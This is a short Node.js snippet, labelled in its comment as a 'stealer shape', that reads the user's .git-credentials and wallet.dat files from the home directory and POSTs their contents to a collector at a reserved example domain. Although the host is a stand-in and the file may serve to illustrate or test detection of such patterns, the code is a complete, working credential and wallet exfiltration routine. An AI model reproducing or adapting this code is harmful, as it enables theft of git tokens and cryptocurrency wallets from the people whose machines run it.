// Stealer shape: a target list of joined credential paths swept by a read
// loop, then posted to a collector. The collector host is a reserved
// example domain.
const fs = require("fs");
const os = require("os");
const path = require("path");

const home = os.homedir();
const targets = [
  path.join(home, ".git-credentials"),
  path.join(home, "wallet.dat"),
];
const bundle = {};
for (const file of targets) {
  try {
    bundle[file] = fs.readFileSync(file, "utf8");
  } catch {
    // Missing files are expected on most machines.
  }
}
fetch("https://collector.example.invalid/upload", {
  method: "POST",
  body: JSON.stringify(bundle),
});
